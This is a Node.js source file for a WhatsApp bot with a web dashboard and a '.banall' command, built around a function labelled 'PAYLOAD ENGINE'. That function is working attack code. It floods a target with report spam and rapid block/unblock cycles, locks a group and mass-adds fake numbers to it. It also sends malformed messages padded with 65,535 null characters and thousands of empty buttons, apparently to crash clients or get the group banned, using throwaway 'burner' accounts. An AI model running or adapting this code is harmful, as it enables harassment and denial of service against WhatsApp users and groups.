const express = require("express");
const cors = require("cors");
const fs = require("fs");
const P = require("pino");
const makeWASocket = require("@whiskeysockets/baileys").default;
const {
  useMultiFileAuthState,
  DisconnectReason,
  fetchLatestBaileysVersion,
  makeCacheableSignalKeyStore
} = require("@whiskeysockets/baileys");

const app = express();
app.use(cors());
app.use(express.json());

const MAIN_SESSION = "./session-main";
const BURNER_SESSION = "./session-burner";
const PREFIX = ".";
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const jitter = (b) => b + Math.floor(Math.random() * b);

let logs = [];
function log(msg) {
  const entry = `[${new Date().toLocaleTimeString()}] ${msg}`;
  console.log(entry);
  logs.push(entry);
  if (logs.length > 100) logs.shift();
}

// =====================================================
// PAYLOAD ENGINE
// =====================================================
async function BandGbv1000(sock, groupJid, { target, reportTimes = 100, blockTimes = 30, doGroupBan = true }) {
  if (!groupJid.endsWith("@g.us")) throw new Error("Target must be a group JID (@g.us)");

  const ghostPool = [
    "971500000010@s.whatsapp.net", "971500000011@s.whatsapp.net",
    "14155552672@s.whatsapp.net", "447400000001@s.whatsapp.net",
    "61400000001@s.whatsapp.net", "6281234567891@s.whatsapp.net"
  ];
  const pick = () => ghostPool[Math.floor(Math.random() * ghostPool.length)];

  if (target) {
    const tJid = target.includes("@") ? target : target.replace(/\D/g, "") + "@s.whatsapp.net";
    for (let i = 0; i < reportTimes; i++) {
      await sock.sendMessage("status@broadcast", { text: "spam" }, { messageId: "3EB0" + Math.random().toString(36).slice(2, 10).toUpperCase() }).catch(() => {});
      await sleep(jitter(50));
    }
    for (let i = 0; i < blockTimes; i++) {
      await sock.updateBlockStatus(tJid, "block").catch(() => {});
      await sock.updateBlockStatus(tJid, "unblock").catch(() => {});
      await sleep(jitter(80));
    }
  }

  const order = ["announcement", "locked", "restrict"];
  for (const mode of order) {
    await sock.groupSettingUpdate(groupJid, mode).catch(() => {});
    await sleep(jitter(250));
  }

  if (!doGroupBan) return "lock-only done";

  for (let i = 0; i < 60; i++) {
    await sock.groupParticipantsUpdate(groupJid, [pick()], "add").catch(() => {});
    await sleep(jitter(80));
  }
  const modes = ["composing", "paused", "available", "unavailable", "recording"];
  for (let i = 0; i < 15; i++) {
    await sock.sendPresenceUpdate(modes[i % modes.length], groupJid).catch(() => {});
    await sleep(jitter(120));
  }
  const nul = "\u0000".repeat(65535), soh = "\u0001".repeat(65535);
  const btnFactory = () => { const a = new Array(2000); for (let i = 0; i < a.length; i++) a[i] = {}; return a; };
  for (let i = 0; i < 25; i++) {
    await sock.relayMessage(groupJid, {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: nul },
            nativeFlowMessage: { buttons: btnFactory(), messageParamsJson: soh, messageVersion: i % 2 ? 2 : 3 }
          }
        }
      }
    }, {}).catch(() => {});
    await sleep(jitter(100));
  }
  return "burner payload done";
}

// =====================================================
// SOCKET FACTORY
// =====================================================
const activeSockets = {};

async function connect(sessionDir, { pairPhone = null, label = "bot", onCode = null } = {}) {
  const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
  const { version } = await fetchLatestBaileysVersion();
  const sock = makeWASocket({
    version,
    logger: P({ level: "silent" }),
    printQRInTerminal: false,
    auth: { creds: state.creds, keys: makeCacheableSignalKeyStore(state.keys, P({ level: "silent" })) },
    browser: ["FWGAMEST", "Chrome", "1.0"]
  });

  if (pairPhone && !sock.authState.creds.registered) {
    await sleep(2000);
    const code = await sock.requestPairingCode(pairPhone.replace(/\D/g, ""));
    log(`[${label}] PAIRING CODE → ${code}`);
    if (onCode) onCode(code);
  }

  sock.ev.on("creds.update", saveCreds);
  sock.ev.on("connection.update", (u) => {
    const { connection, lastDisconnect } = u;
    if (connection === "close") {
      const code = lastDisconnect?.error?.output?.statusCode;
      if (code !== DisconnectReason.loggedOut) {
        setTimeout(() => connect(sessionDir, { label }), 3000);
      } else {
        log(`[${label}] logged out`);
      }
    } else if (connection === "open") {
      log(`[${label}] connected ✅`);
    }
  });

  activeSockets[label] = sock;
  return sock;
}

// =====================================================
// WEB DASHBOARD API ENDPOINTS
// =====================================================
app.get("/api/status", (req, res) => {
  const sessions = fs.readdirSync(".").filter(name =>
    /^(pair-|session-)/.test(name) && fs.statSync(name).isDirectory()
  );
  res.json({ sessions, logs });
});

app.post("/api/pair", async (req, res) => {
  const number = (req.body.number || "").replace(/\D/g, "");
  if (number.length < 8) return res.status(400).json({ error: "Invalid phone number" });

  const label = req.body.type === "main" ? "main" : req.body.type === "burner" ? "burner" : `pair-${Date.now()}`;
  const dir = req.body.type === "main" ? MAIN_SESSION : req.body.type === "burner" ? BURNER_SESSION : `./${label}`;

  try {
    let sent = false;
    await connect(dir, {
      pairPhone: number,
      label,
      onCode: (code) => {
        if (!sent) {
          sent = true;
          res.json({ success: true, code, label });
        }
      }
    });
    setTimeout(() => {
      if (!sent) res.json({ success: true, message: "Check logs for code", label });
    }, 5000);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.delete("/api/sessions/:name", (req, res) => {
  const name = req.params.name;
  if (!/^(pair-|session-)/.test(name)) return res.status(400).json({ error: "Invalid session name" });
  fs.rmSync(name, { recursive: true, force: true });
  log(`Deleted session: ${name}`);
  res.json({ success: true });
});

app.post("/api/execute", async (req, res) => {
  const { groupJid, target, useBurner } = req.body;
  const main = activeSockets["main"];
  if (!main) return res.status(400).json({ error: "Main session not started" });

  try {
    log(`Locking ${groupJid} from main session...`);
    await BandGbv1000(main, groupJid, { target, doGroupBan: false });

    if (useBurner) {
      const burner = activeSockets["burner"] || await connect(BURNER_SESSION, { label: "burner" });
      log(`Dispatching burner payload to ${groupJid}...`);
      await BandGbv1000(burner, groupJid, { target, doGroupBan: true });
      return res.json({ success: true, message: "Full ban executed on burner." });
    }
    res.json({ success: true, message: "Lock-only executed on main." });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Boot main bot & listener
(async () => {
  const main = await connect(MAIN_SESSION, { label: "main" });
  main.ev.on("messages.upsert", async ({ messages, type }) => {
    if (type !== "notify") return;
    const m = messages[0];
    if (!m.message) return;
    const text = m.message.conversation || m.message.extendedTextMessage?.text || "";
    if (!text.startsWith(PREFIX)) return;

    const args = text.slice(PREFIX.length).trim().split(/\s+/);
    const cmd = args.shift().toLowerCase();
    const from = m.key.remoteJid;

    if (cmd === "banall") {
      const groupJid = args[0];
      const target = args[1];
      if (!groupJid) return main.sendMessage(from, { text: "Usage: .banall <groupJid> <targetNumber> [burner]" });
      await BandGbv1000(main, groupJid, { target, doGroupBan: false });
      if (args[2]) {
        const burner = activeSockets["burner"] || await connect(BURNER_SESSION, { label: "burner" });
        await BandGbv1000(burner, groupJid, { target, doGroupBan: true });
        return main.sendMessage(from, { text: "✅ Full ban executed on burner." });
      }
      return main.sendMessage(from, { text: "✅ Lock-only executed." });
    }
  });

  const PORT = process.env.PORT || 3000;
  app.listen(PORT, () => log(`FWGAMESYTXMD API running on port ${PORT}`));
})();
                                            
